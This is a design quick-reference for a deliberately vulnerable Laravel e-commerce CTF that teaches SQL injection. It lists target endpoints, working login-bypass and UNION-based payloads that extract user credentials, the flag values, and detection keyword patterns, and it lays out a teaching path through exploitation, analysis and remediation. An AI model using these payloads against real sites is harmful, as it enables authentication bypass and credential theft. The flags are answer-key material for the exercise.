# E-Commerce CTF - Architecture Quick Reference

**Purpose**: Quick lookup guide for the complete architecture design  
**Full Documentation**: See ARCHITECTURE.md for complete details

---

## 🎯 Project Overview

| Aspect              | Details                                            |
| ------------------- | -------------------------------------------------- |
| **Framework**       | Laravel (production-like structure)                |
| **Database**        | MySQL (intentionally vulnerable)                   |
| **Vulnerabilities** | 3 types of SQL injection                           |
| **CTF Flags**       | 4 discoverable flags (easy → hard)                 |
| **Learning Path**   | Exploitation → Analysis → Remediation → Validation |

---

## 🔓 Vulnerability Quick Map

### 1️⃣ Login SQL Injection (EASY)

```
Endpoint:     POST /login
Parameter:    username
Payload:      admin' --
Target:       AuthService::validateCredentials()
Query:        SELECT * FROM users WHERE username = '$username'
Result:       Bypass password authentication
Flag:         FLAG{sql_injection_admin_login_bypass}
Points:       100
```

### 2️⃣ UNION-Based SQLi (MEDIUM)

```
Endpoint:     GET /products/search
Parameter:    q (search query)
Payload:      ' UNION SELECT id,name,email,password,role,created_at FROM users --
Target:       ProductService::searchProducts()
Query:        SELECT id,name,price,category,rating,description FROM products
              WHERE name LIKE '%$search%'
Result:       Extract user data in search results
Flag:         FLAG{union_select_secrets_table_found}
Points:       200
Step 1:       Determine column count: ' ORDER BY 6--
Step 2:       Build UNION: ' UNION SELECT 1,2,3,4,5,6 --
Step 3:       Replace columns with target data
```

### 3️⃣ Error-Based SQLi (HARD)

```
Endpoint:     GET /admin/users
Parameter:    Query parameters
Payload:      Various error-triggering syntax
Target:       DashboardController::getUsers()
Result:       MySQL errors expose database info
Flag:         FLAG{mysql_5.7.36_ubuntu_version_extracted}
Points:       300
Method:       Craft queries to trigger informative errors
Display:      Full errors shown in /admin/attack-logs page
```

---

## 📊 Database Table Reference

### Core Tables

| Table         | Purpose            | Attack Surface                    |
| ------------- | ------------------ | --------------------------------- |
| `users`       | Login credentials  | String concat query - SQLi target |
| `products`    | Product catalog    | UNION injection point             |
| `secrets`     | CTF flags storage  | Query via UNION                   |
| `attack_logs` | Attack evidence    | Evidence display                  |
| `audit_logs`  | Activity trails    | Forensics/evidence                |
| `categories`  | Product categories | -                                 |
| `carts`       | Shopping carts     | Eloquent (safe)                   |
| `orders`      | Order data         | Eloquent (safe)                   |
| `reviews`     | Product reviews    | Eloquent (safe)                   |

### Flag Storage (secrets table)

| ID  | Key              | Value                     | Difficulty | Category        |
| --- | ---------------- | ------------------------- | ---------- | --------------- |
| 1   | flag_login_sqli  | FLAG{...admin...}         | Easy       | login_injection |
| 2   | flag_union_sqli  | FLAG{...secrets...}       | Medium     | union_injection |
| 3   | flag_error_based | FLAG{...mysql_version...} | Hard       | error_injection |

---

## 🛣️ Route Map

### Vulnerable Routes

```
POST   /login                    → AuthController::authenticate() [VULNERABLE]
GET    /products/search          → ProductController::search() [VULNERABLE]
GET    /products/{id}            → ProductController::show() [VULNERABLE]
GET    /products/category/{slug} → ProductController::getByCategory() [VULNERABLE]
GET    /api/products/filter      → ProductController::filter() [VULNERABLE]
GET    /admin/users              → DashboardController::getUsers() [VULNERABLE]
GET    /admin/orders             → DashboardController::getOrders() [VULNERABLE]
```

### Safe Routes (Using Eloquent ORM)

```
POST   /register                 → AuthController::register() [SAFE]
POST   /cart/add                 → CartController::store() [SAFE]
POST   /checkout                 → CartController::checkout() [SAFE]
POST   /orders                   → OrderController::create() [SAFE]
All admin POST/PUT/DELETE        → [SAFE]
```

---

## 🔐 Middleware Execution Order

```
1. TrustProxies
2. CheckForMaintenanceMode
3. ValidatePostSize
4. TrimStrings & ConvertEmptyStringsToNull
5. ⭐ DispatchQueriesRecorder [CUSTOM]        ← Enables query logging
6. ⭐ QueryLoggingMiddleware [CUSTOM]         ← Detects patterns
7. ⭐ DetectSuspiciousActivity [CUSTOM]       ← Real-time detection
8. ⭐ LogUserActivity [CUSTOM]                ← Audit trail
9. ⭐ AttackLoggingMiddleware [CUSTOM]        ← Store evidence
10. EncryptCookies & AddQueuedCookiesToResponse
11. StartSession
12. ShareErrorsFromSession
13. VerifyCsrfToken
14. Authenticate [Route middleware]
15. CheckAdminRole [Route middleware]
→ Controller execution
```

---

## 📝 Logging System

### File-Based Logs

```
storage/logs/
├─ laravel.log          ← Default Laravel errors/events
├─ queries.log          ← SQL queries executed [CUSTOM]
├─ attacks.log          ← Suspicious activity [CUSTOM]
└─ error.log            ← Application errors [CUSTOM]
```

### Database Logs

```
audit_logs table:
└─ User activity tracking (who did what, when, from where)

attack_logs table:
└─ Full attack evidence (payloads, patterns, errors, success status)
```

### Admin View

```
GET /admin/attack-logs
└─ Display all attack attempts with:
   ├─ Full payload
   ├─ Detected patterns
   ├─ Severity level
   ├─ SQL error message
   ├─ Attacker IP
   └─ Success status
```

---

## 🎓 Learning Progression

### Stage 1: Exploitation (Week 1-2)

```
Objective: Find and exploit vulnerabilities
├─ Scan for SQL injection entry points
├─ Test payloads on each vector
├─ Capture flags
├─ Document findings
└─ Generate attack report
```

### Stage 2: Analysis (Week 3-4)

```
Objective: Understand vulnerabilities
├─ Review vulnerable code
├─ Study root causes
├─ Analyze attack logs
├─ Learn detection techniques
└─ Create analysis document
```

### Stage 3: Remediation (Week 5-6)

```
Objective: Fix all vulnerabilities
├─ Implement parameterized queries
├─ Add input validation
├─ Deploy secure version
├─ Re-test attacks (should fail)
└─ Submit secure code
```

### Stage 4: Validation (Week 7-8)

```
Objective: Verify security improvements
├─ Penetration test secure version
├─ Confirm all attacks blocked
├─ Verify functionality preserved
├─ Present findings
└─ Demonstrate understanding
```

---

## 📁 Key File Locations

| File                                                 | Purpose           | Status     |
| ---------------------------------------------------- | ----------------- | ---------- |
| `app/Http/Controllers/AuthController.php`            | Login handler     | VULNERABLE |
| `app/Services/AuthService.php`                       | Auth logic        | VULNERABLE |
| `app/Http/Controllers/ProductController.php`         | Product logic     | VULNERABLE |
| `app/Services/ProductService.php`                    | Search service    | VULNERABLE |
| `app/Http/Controllers/Admin/DashboardController.php` | Admin panel       | VULNERABLE |
| `app/Http/Middleware/DispatchQueriesRecorder.php`    | Query logging     | CUSTOM     |
| `app/Http/Middleware/QueryLoggingMiddleware.php`     | Pattern detection | CUSTOM     |
| `app/Http/Middleware/AttackLoggingMiddleware.php`    | Evidence storage  | CUSTOM     |
| `resources/views/auth/login.blade.php`               | Login form        | -          |
| `resources/views/admin/attack-logs.blade.php`        | Attack viewer     | DISPLAY    |
| `database/migrations/create_users_table.php`         | User schema       | -          |
| `database/migrations/create_secrets_table.php`       | Flag storage      | -          |
| `database/migrations/create_attack_logs_table.php`   | Evidence storage  | -          |

---

## 🔍 Attack Detection Patterns

Middleware looks for these patterns in requests:

```
Quotes:               ' "
SQL Keywords:         UNION SELECT DROP EXEC INSERT DELETE UPDATE
Comments:             -- # /* */
Escape Attempts:      \\
Separators:           ;
Special Chars:        * $ @
```

---

## ✅ Implementation Checklist

### Phase 1: Database

- [ ] Create migrations (9 tables)
- [ ] Create Eloquent models
- [ ] Create seeders
- [ ] Run migrations & seeds
- [ ] Verify schema

### Phase 2: Code

- [ ] AuthService with string concatenation vulnerability
- [ ] ProductService with UNION point
- [ ] Controllers routing to services
- [ ] Models with relationships

### Phase 3: Views

- [ ] Login form
- [ ] Product listing
- [ ] Search results
- [ ] Admin dashboard
- [ ] Attack log viewer

### Phase 4: Middleware

- [ ] 6 custom middleware classes
- [ ] Query logging configuration
- [ ] Pattern detection
- [ ] Attack evidence storage

### Phase 5: Testing

- [ ] Verify login SQLi works
- [ ] Verify UNION SQLi works
- [ ] Verify error-based SQLi works
- [ ] Verify all flags discoverable
- [ ] Generate sample attack logs

---

## 🎯 Success Metrics

| Metric             | Success Criteria                      |
| ------------------ | ------------------------------------- |
| **Realism**        | Looks like real e-commerce site       |
| **Exploitability** | All 3 SQLi types work as intended     |
| **Auditability**   | Complete logs of all attacks          |
| **Educability**    | Students learn exploitation + defense |
| **Difficulty**     | Easy → Medium → Hard flags            |
| **Assessment**     | Teachers can grade objectively        |

---

## 📋 Module Responsibility Matrix

| Module            | Vulnerable | Purpose                |
| ----------------- | ---------- | ---------------------- |
| Auth              | ✅ YES     | Login SQLi entry point |
| Product           | ✅ YES     | UNION injection point  |
| Admin             | ⚠️ PARTIAL | Error leakage display  |
| Audit             | ❌ NO      | Secure logging only    |
| Cart/Order/Review | ❌ NO      | Eloquent ORM (safe)    |

---

## 🚀 Quick Start (When Coding Begins)

1. **Setup Database**

    ```bash
    php artisan migrate:fresh --seed
    ```

2. **Verify Tables Created**

    ```bash
    php artisan tinker
    >>> User::count()
    >>> Product::count()
    >>> Secret::count()
    ```

3. **Test Login Vulnerability**

    ```
    Username: admin' --
    Password: anything
    Expected: Login succeeds
    ```

4. **Test UNION Vulnerability**

    ```
    Search: ' UNION SELECT 1,2,username,4,5,6 FROM users --
    Expected: Usernames appear in search results
    ```

5. **View Attack Logs**
    ```
    GET /admin/attack-logs
    Expected: See all attack attempts with full details
    ```

---

**Full Documentation**: See ARCHITECTURE.md for complete details  
**Status**: Design Complete - Ready for Implementation  
**Next Phase**: Code Implementation (Follow 5-phase roadmap)
